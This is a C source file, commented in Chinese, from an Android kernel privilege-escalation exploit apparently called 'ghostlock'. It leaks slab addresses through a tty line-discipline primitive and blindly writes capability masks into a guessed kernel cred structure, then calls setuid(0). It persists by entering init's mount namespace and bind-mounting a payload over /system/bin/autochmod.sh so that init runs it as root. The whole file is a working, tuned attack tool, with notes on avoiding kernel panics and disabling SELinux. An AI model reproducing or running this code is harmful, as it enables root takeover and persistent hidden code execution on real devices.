/*
 * gl_cred.c — 提权变现链实现（从 ghostlock_v78.c 搬迁，判据与顺序按实测结论固定）
 *
 * 关键实测结论（改动前务必读，每一条都对应一次 panic）：
 *   ① 命中判据 = 读回 /proc/self/status 的 CapEff。它读的就是本进程自己的 cred，
 *      读回 == GL_CAP_MASK 即证明写中的是活跃 cred。**不要**用 setgid()==0 当判据：
 *      capable(CAP_SETGID) 会走 SELinux capability 类检查，Enforcing 下即使 cap 位
 *      有也被拒成 EPERM ⇒ 会把真命中误判成假阳性、白转到超时。
 *   ② 三写顺序 eff → perm → inh，**全部在身份变更之前**。因为
 *      setgid/setgroups/setuid 都走 prepare_creds + commit_creds，会把我们写的那个
 *      cred 变成已释放对象，之后再按旧地址写 = 往已释放 slab 写 ⇒ 必然 panic。
 *   ③ setuid(0) 之后必须立刻 unsetenv("LD_PRELOAD")：
 *      Termux 给子进程设了 libtermux-exec-ld-preload.so；uid=0 但域仍是
 *      untrusted_app，读不了 termux_data_file（700）⇒ 之后任何 exec 都
 *      "CANNOT LINK EXECUTABLE" ⇒ 链断 + panic。
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include "gl_cred.h"
#include "gl_common.h"
#include "gl_ldisc.h"
#include "gl_log.h"
#include "gl_prim.h"

#include <errno.h>
#include <grp.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <fcntl.h>
#include <sched.h>
#include <unistd.h>

#define LEAK_DRAIN  3000        /* 排空 cred_jar freelist 的泄漏次数（100 远不够） */

unsigned long gl_cred_capeff(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    if (!f) return 0;
    char line[256];
    unsigned long v = 0;
    while (fgets(line, sizeof line, f))
        if (!strncmp(line, "CapEff:", 7)) v = strtoul(line + 7, NULL, 16);
    fclose(f);
    return v;
}

/* 候选偏移：顺序分配区，方向取决于 slab freelist 顺序 ⇒ 双向覆盖。
 * ±16 是实测能覆盖到的范围；更大的偏移基本说明 freelist 已被扰动，重跑更快。 */
/* ★2026-10-25 大改：候选从 25 个缩到 3 个。
 *   原因：**每个未命中的候选都是一次"往随机地址写 0x102d30ff"的盲写** —— 若该地址是活的
 *   内核对象（binder 节点/页表/VMA 字段…），污染不会当场炸，而是延迟几十秒到几分钟后
 *   在完全无关的路径上爆掉。今天三次 panic 里两次正是这么来的（实证）：
 *     21:44 binder_inc_ref_for_node  故障地址 0x102d312f ≈ 我们的 cap 值页+0x12f（x19=0x102d30d7）
 *     22:33 smaps_pte_range          故障地址 ffffffbeff40b4e0（被污染的页表走出的野指针）
 *   实测命中几乎总是 k=+1（leak 出来的 H 很准）；未命中应该**重新 leak**，而不是继续往下猜。
 *   ★取舍（2026-10-26 实测）：砍到 3 个候选时有一轮 9 次全落空 ⇒ 太窄；取 6 个
 *   （±1..±3）× 3 轮 = 最多 18 次盲写（原 75 次），兼顾命中率与暴露面。
 *   真要再压暴露面，正确方向是**校验 H 的有效性**（H 假时盲写会落到 cred slab 之外，
 *   那两次延迟 panic 就是这么来的），而不是一味砍候选。 */
static const int kCand[] = { 1, -1, 2, -2, 3, -3 };


/* ── anchor：链闭合后在**同一进程内**完成"进 init 的 mount ns + bind 覆盖 + 触发" ──
 *
 * ★ 2026-11-04 实测通过的完整链路（改动前务必读）：
 *   链(三写) → setns(/proc/1/ns/mnt) → umount 旧层 ×N → chcon/setxattr 同标签
 *   → mount --bind → fork+setexeccon(system_app)+setprop ctl.start <svc>
 *   → **init 执行被覆盖的 /system/bin/autochmod.sh** → payload 以 uid=0 / u:r:init:s0 运行
 *
 * ★ 三个必须遵守的操作约束：
 *   ① payload **不能写 /data/local/tmp**（init 域/toolbox 域会被拒），日志必须写 /sdcard；
 *   ② `adb push` 会换 inode，改完 payload 必须**重新 bind**（或用同一 inode 原地写）；
 *   ③ bind 会累积（实测 8 层），绑定前必须先循环 umount。
 *
 * ★ 触发不需要 root：Permissive 下 uid2000 执行
 *   `runcon u:r:system_app:s0 setprop ctl.start testKit` 即可（rc=0，init 真的会起服务）。
 *   ⇒ 每个 boot 只要成功挂一次 bind，后续所有迭代都不用再跑链。
 * 为什么放进程内：实测 `cred <slide> -- cmd` 会因 argv/栈帧变化让写原语落空
 * （ldisc 6/6 全败），而 `cred <slide>`（无 cmd）一次就成。所以 anchor 必须
 * 在 cmd_argc==0 的同一路径里做，不能靠 exec 传参。
 */
static char g_anchor_pay[128];
static char g_anchor_svc[32];

void gl_anchor_enable(const char *pay, const char *svc)
{
    snprintf(g_anchor_pay, sizeof g_anchor_pay, "%s", pay ? pay : "");
    snprintf(g_anchor_svc, sizeof g_anchor_svc, "%s", svc ? svc : "testKit");
}

static int gl_read_selinux_label(const char *path, char *out, size_t cap)
{
    ssize_t n = getxattr(path, "security.selinux", out, cap - 1);
    if (n <= 0) return -1;
    while (n > 0 && out[n - 1] == '\0') n--;
    out[n] = '\0';
    return 0;
}

int gl_anchor(const char *pay, const char *target, const char *svc)
{
    char lbl[160];
    int fd, rc = -1;

    if (gl_read_selinux_label(target, lbl, sizeof lbl) != 0) {
        gl_warn("anchor: 读标签失败 %s errno=%d", target, errno);
        return -1;
    }
    gl_info("anchor: orig_lbl=%s", lbl);

    {
        char cur[160];
        if (gl_read_selinux_label(pay, cur, sizeof cur) == 0)
            gl_info("anchor: 拷贝后实际标签=%s", cur);
        else
            gl_warn("anchor: 读拷贝后标签失败 errno=%d", errno);
    }

    if (setxattr(pay, "security.selinux", lbl, strlen(lbl) + 1, 0) != 0)
        gl_warn("anchor: setxattr errno=%d（Permissive 下可能仍能 exec）", errno);
    else
        gl_info("anchor: stub 标签 = %s", lbl);

    /* 自检：目标服务是否真的存在（rc 里有没有 "service <svc>"） */
    {
        static const char *rcs[] = {"/init.rc", "/init.oppo.rc", "/init.oppo.debug.rc",
                                    "/vendor/etc/init/hw/init.oppo.debug.rc", NULL};
        char pat[64];
        int i, found = 0;
        snprintf(pat, sizeof pat, "service %s", svc);
        for (i = 0; rcs[i]; i++) {
            int f2 = open(rcs[i], O_RDONLY);
            char buf[8192];
            ssize_t n2;
            if (f2 < 0) { gl_info("anchor: %s 打不开(errno=%d)", rcs[i], errno); continue; }
            while ((n2 = read(f2, buf, sizeof buf - 1)) > 0) {
                buf[n2] = 0;
                if (strstr(buf, pat)) { found = 1; break; }
            }
            close(f2);
            gl_info("anchor: %s %s '%s'", rcs[i], found ? "包含" : "未见", pat);
            if (found) break;
        }
        if (!found) gl_warn("anchor: 所有 rc 里都没找到 '%s' ⇒ ctl.start 不会有效果", pat);
    }

    /* 把两个 rc 拷出来（644），便于离线核对"是否被 import / 服务定义长什么样" */
    {
        static const char *pairs[][2] = {
            {"/init.rc", "/data/local/tmp/rc_main.txt"},
            {"/init.oppo.debug.rc", "/data/local/tmp/rc_debug.txt"},
            {NULL, NULL}
        };
        int i;
        for (i = 0; pairs[i][0]; i++) {
            int in = open(pairs[i][0], O_RDONLY), out;
            char b[4096];
            ssize_t n3;
            if (in < 0) { gl_warn("dump: 打不开 %s", pairs[i][0]); continue; }
            out = open(pairs[i][1], O_WRONLY | O_CREAT | O_TRUNC, 0644);
            if (out < 0) { close(in); continue; }
            while ((n3 = read(in, b, sizeof b)) > 0) {
                ssize_t off = 0;
                while (off < n3) {
                    ssize_t w3 = write(out, b + off, (size_t)(n3 - off));
                    if (w3 <= 0) break;
                    off += w3;
                }
            }
            close(out); close(in);
            chmod(pairs[i][1], 0644);
            gl_info("dump: %s -> %s", pairs[i][0], pairs[i][1]);
        }
    }

    {
        char cur[160];
        if (gl_read_selinux_label(pay, cur, sizeof cur) == 0)
            gl_info("anchor: setxattr 后标签=%s", cur);
    }

    fd = open("/proc/1/ns/mnt", O_RDONLY);
    if (fd < 0) { gl_warn("anchor: open /proc/1/ns/mnt errno=%d", errno); return -1; }
    if (setns(fd, CLONE_NEWNS) != 0) { gl_warn("anchor: setns errno=%d", errno); close(fd); return -1; }
    close(fd);
    gl_info("anchor: 已进入 init 的 mount ns");

    /* ★把 payload 落到 tmpfs（历史方案 /data/.glrt）：重启即消失，不留 chcon 残骸，
     *   且目录 0777 ⇒ 之后可直接 `cat > /data/.glrt/pay.sh` 原地改内容（inode 不变）。 */
    {
        const char *tdir = "/data/.glrt";
        const char *tdst = "/data/.glrt/pay.sh";
        struct stat st;

        mkdir(tdir, 0777);
        chmod(tdir, 0777);
        umount(tdir);          /* 已挂过（可能是旧参数）⇒ 先卸掉再按新参数挂 */
        /* ★context= 让 tmpfs 里新建的文件直接带 oppodebugtool_exec 标签：
         *   tmpfs 上的 setxattr("security.selinux") 不生效，文件会落成 shell_tmpfs，
         *   而 init 对没有域转移的服务会直接拒绝（实测 "does not have a SELinux domain defined"）。 */
        if (mount("tmpfs", tdir, "tmpfs", 0,
                  "mode=0777,context=u:object_r:oppodebugtool_exec:s0") != 0 && errno != EBUSY)
            gl_warn("anchor: mount tmpfs %s 失败 errno=%d（继续用原路径）", tdir, errno);
        else
            gl_info("anchor: tmpfs 就绪 %s", tdir);

        if (stat(tdst, &st) != 0) {
            int in = open(pay, O_RDONLY), out;
            char b[4096];
            ssize_t n;
            if (in < 0) { gl_warn("anchor: 打不开源 payload %s", pay); }
            else {
                out = open(tdst, O_WRONLY | O_CREAT | O_TRUNC, 0777);
                if (out < 0) gl_warn("anchor: 创建 %s 失败 errno=%d", tdst, errno);
                else {
                    while ((n = read(in, b, sizeof b)) > 0) {
                        ssize_t off = 0;
                        while (off < n) {
                            ssize_t w = write(out, b + off, (size_t)(n - off));
                            if (w <= 0) break;
                            off += w;
                        }
                    }
                    close(out);
                    chmod(tdst, 0777);
                    gl_info("anchor: payload 已拷入 %s（0777，可直接原地改写）", tdst);
                }
                close(in);
            }
        } else {
            gl_info("anchor: %s 已存在 ⇒ 保留（不覆盖你改过的内容）", tdst);
        }
        pay = tdst;   /* 之后 chcon / bind 都用 tmpfs 里的这份 */
    }

    /* ★先把历史遗留的 bind 层全部卸掉（实测会累积到 8 层，最上层可能是已失效的旧 inode） */
    {
        int k, done = 0;
        for (k = 0; k < 12; k++) {
            if (umount(target) != 0) { done = 1; break; }
        }
        gl_info("anchor: 清理旧 bind %d 层%s", k, done ? "" : "（已达上限）");
    }

    if (mount(pay, target, NULL, MS_BIND, NULL) != 0) {
        gl_warn("anchor: mount --bind errno=%d", errno);
        return -1;
    }
    gl_info("anchor: bind 成功 %s -> %s", pay, target);

    /* 回读 mountinfo：确认这个 bind 在本 ns（=init 的 ns）里真的可见 */
    {
        int f3 = open("/proc/self/mountinfo", O_RDONLY);
        char b3[8192];
        ssize_t n4;
        int hits = 0;
        if (f3 >= 0) {
            while ((n4 = read(f3, b3, sizeof b3 - 1)) > 0) {
                char *p3 = b3, *nl;
                b3[n4] = 0;
                while ((nl = strchr(p3, '\n')) != NULL) {
                    *nl = 0;
                    if (strstr(p3, "autochmod.sh")) hits++;
                    p3 = nl + 1;
                }
            }
            close(f3);
        }
        gl_info("anchor: mountinfo 里 autochmod.sh 条目数=%d", hits);
        /* 再验一次内容：读 target 前 64 字节，看是不是我们的 stub */
        {
            int f4 = open(target, O_RDONLY);
            if (f4 >= 0) {
                char h[65];
                ssize_t n5 = read(f4, h, 64);
                close(f4);
                struct stat st;
                if (n5 > 0) { h[n5] = 0; gl_info("anchor: target 首行=[%s]", h); }
                if (stat(target, &st) == 0) gl_info("anchor: target size=%ld", (long)st.st_size);
                if (stat(pay, &st) == 0)    gl_info("anchor: pay    size=%ld", (long)st.st_size);
            } else {
                gl_warn("anchor: 读 target 失败 errno=%d", errno);
            }
        }
    }

    {
        pid_t p = fork();
        if (p == 0) {
            int f = open("/proc/self/attr/exec", O_WRONLY);
            if (f >= 0) { ssize_t w = write(f, "u:r:system_app:s0", 18); (void)w; close(f); }
            execl("/system/bin/setprop", "setprop", "ctl.start", svc, (char *)NULL);
            _exit(127);
        }
        if (p > 0) {
            int st = 0;
            waitpid(p, &st, 0);
            gl_info("anchor: setprop(status=%d) 已触发 %s", st, svc);
            rc = 0;
        } else {
            gl_warn("anchor: fork 失败 errno=%d", errno);
        }
    }
    return rc;
}

int gl_cred_root(unsigned long slide, int cmd_argc, char **cmd_argv)
{
    int fd = -1;
    int won = 0, budget_out = 0;
    long long t0;

    /* ① ldisc 通道（失败即返回；所有出口都要 gl_ldisc_close） */
    fd = gl_ldisc_open(slide);
    if (fd < 0) return 1;

    /* ② 排空 freelist */
    gl_info("排空 cred_jar freelist（%d 次泄漏）...", LEAK_DRAIN);
    {
        unsigned long h = 0, prev = 0;
        for (int i = 0; i < LEAK_DRAIN; i++) {
            h = gl_ldisc_leak(fd);
            if (i >= LEAK_DRAIN - 8) {
                gl_info("  leak%4d H=%#lx Δ=%ld", i, h, (long)(h - prev));
                prev = h;
            }
        }
    }

    /* ③ H_last + prctl 背靠背 */
    {
        unsigned long h_last = gl_ldisc_leak(fd);
        gl_info("H_last=%#lx（预测活跃 cred = H_last ± k*0x%x）", h_last, GL_CRED_STRIDE);

        errno = 0;
        int pr = prctl(PR_SET_KEEPCAPS, 1, 0, 0, 0);
        gl_info("prctl(PR_SET_KEEPCAPS)=%d errno=%d", pr, errno);
        gl_info("CapEff(写前)=%#lx", gl_cred_capeff());

        /* ④ 候选扫描 */
        t0 = gl_now_ms();
        for (int cycle = 0; cycle < GL_SCAN_CYCLES && !won && !budget_out; cycle++) {
            unsigned long H = (cycle == 0) ? h_last : gl_ldisc_leak(fd);
            if (cycle > 0) {
                gl_info("== 第 %d 个循环：H=%#lx + prctl 重掷（已耗时 %lldms）",
                        cycle + 1, H, gl_now_ms() - t0);
                errno = 0;
                prctl(PR_SET_KEEPCAPS, 1, 0, 0, 0);
            }
            for (unsigned i = 0; i < GL_ARRAY_LEN(kCand) && !won; i++) {
                if (gl_now_ms() - t0 > GL_SCAN_BUDGET_MS) {
                    budget_out = 1;
                    gl_warn("扫描超时（%lldms > %dms）⇒ 就地收手，请重跑",
                            gl_now_ms() - t0, GL_SCAN_BUDGET_MS);
                    break;
                }
                int k = kCand[i];
                unsigned long cred = GL_LINEAR_BASE + H + (long)k * GL_CRED_STRIDE;
                int w = gl_write(cred + GL_CRED_CAP_EFF, GL_CAP_MASK);
                unsigned long ce = gl_cred_capeff();

                if (ce != GL_CAP_MASK) {
                    gl_info("候选 k=%+d cred=%#lx 写=%s CapEff=%#lx",
                            k, cred, w == 1 ? "中" : "空", ce);
                    continue;
                }
                /* 读回命中 ⇒ 这就是活跃 cred。四写必须在身份变更之前完成。 */
                gl_write(cred + GL_CRED_CAP_PERM, GL_CAP_MASK);
                gl_write(cred + GL_CRED_CAP_INH,  GL_CAP_MASK);
                /* ★第 4 写（bset）只在"要 exec 出带 caps 的程序"时才需要：
                 *   exec 时 cap_bprm_set_creds 会 permitted ∩ bset，不抬就裁回 0xc0。
                 *   但 anchor 模式全程进程内（setns/mount/setxattr），最后 exec 的 setprop
                 *   不需要 caps ⇒ 少写一次 = 少一次暴露（旧版三写实测更稳）。 */
                /* ★四写（含 bset）对 anchor 也是必需的（2026-11-04 实测对照）：
                 *   setuid(0) 会走 cap_emulate_setxuid()，把 cap_effective 按 bset 求交；
                 *   三写时 bset 仍是 shell 的 0xc0 ⇒ setns/mount 时好时坏（14:23 成、15:19 败）。
                 *   抬了 bset 就与 bset 无关，行为确定。 */
                gl_write(cred + GL_CRED_CAP_BSET, GL_CAP_MASK);
                won = 1;
                gl_info("★★★ 命中 k=%+d cred=%#lx（eff/perm/inh/bset 四写完成）", k, cred);
            }
        }
    }

    if (!won) {
        gl_ldisc_close(fd);
        gl_warn("未命中（%d 循环 × %u 候选%s）；重跑即可（slide 会重读）",
                GL_SCAN_CYCLES, (unsigned)GL_ARRAY_LEN(kCand),
                budget_out ? "，因超时中断" : "全落空");
        return 1;
    }

    /* ⑤ 出口：先复原 ldisc（退出纪律），再身份变更 */
    gl_ldisc_close(fd);
    fd = -1;

    gl_info("⇒ setgroups(0) / setgid(0) / setuid(0)");
    errno = 0;
    int sgr = setgroups(0, NULL);
    gl_info("setgroups(0)=%d errno=%d", sgr, errno);
    errno = 0;
    int sg = setgid(0);
    gl_info("setgid(0)=%d errno=%d gid=%d egid=%d", sg, errno, getgid(), getegid());
    errno = 0;
    int su = setuid(0);
    gl_info("setuid(0)=%d errno=%d uid=%d euid=%d", su, errno, getuid(), geteuid());

    /* ★必须紧跟在 setuid 之后：见文件头 ③ */
    unsetenv("LD_PRELOAD");
    unsetenv("LD_LIBRARY_PATH");

    /* ★★ 真判据（2026-10-24 修）：身份变更必须真的生效才算闭合。
     *   写到了 k=+1 那种「别人的 cred」时，上面三个调用会全部 EPERM，
     *   但内存里那个 cred 的 cap_effective 确实被改了 —— 旧版只看它，
     *   于是照样打印「全链闭合」，调用方（01/03）以为自己是 root，
     *   后续命令实际在 uid 2000 下跑（实测把 off 的 umount 骗成了 EPERM）。 */
    if (getuid() != 0 || geteuid() != 0) {
        gl_warn("!! 身份变更未生效（setgroups=%d setgid=%d setuid=%d，uid=%d euid=%d）",
                sgr, sg, su, getuid(), geteuid());
        /* ★两种失败必须分开报，否则会把人引到错误方向（实测踩过）：
         *   CapEff 已是 mask ⇒ cred 写对了，被拒的是 capable(CAP_SETUID/GID) ——
         *     99% 是 SELinux 还在 Enforcing（capability 类检查在 Enforcing 下拒）
         *     ⇒ 先跑 00.selinux-set.sh off，再重跑链。
         *   CapEff 不是 mask ⇒ 真没命中（写到了别人/空洞）⇒ 重跑换候选。 */
        if (gl_cred_capeff() == GL_CAP_MASK)
            gl_warn("   CapEff 已是 %#lx ⇒ cred 写对了，被拒的是 capable()：SELinux 还在 Enforcing？"
                    "先跑 00.selinux-set.sh off 再重跑", GL_CAP_MASK);
        else
            gl_warn("   命中的不是本进程的 cred（CapEff 未变）⇒ 本轮作废，重跑");
        return 1;
    }

    if (cmd_argc > 0 && cmd_argv && cmd_argv[0]) {
        gl_info("★★★ 全链闭合；以 root 执行：%s", cmd_argv[0]);
        gl_log_close();
        execvp(cmd_argv[0], cmd_argv);
        gl_warn("execvp 失败 errno=%d", errno);
        return 1;
    }

    if (g_anchor_pay[0]) {
        gl_info("★★★ 全链闭合；执行 anchor（进程内）");
        gl_log_close();
        gl_anchor(g_anchor_pay, "/system/bin/autochmod.sh", g_anchor_svc);
        return 0;
    }

    gl_info("★★★ 全链闭合：uid=0(root) + caps；进程驻留保 root（Ctrl-C 结束）");
    for (;;) pause();
    return 0;
}
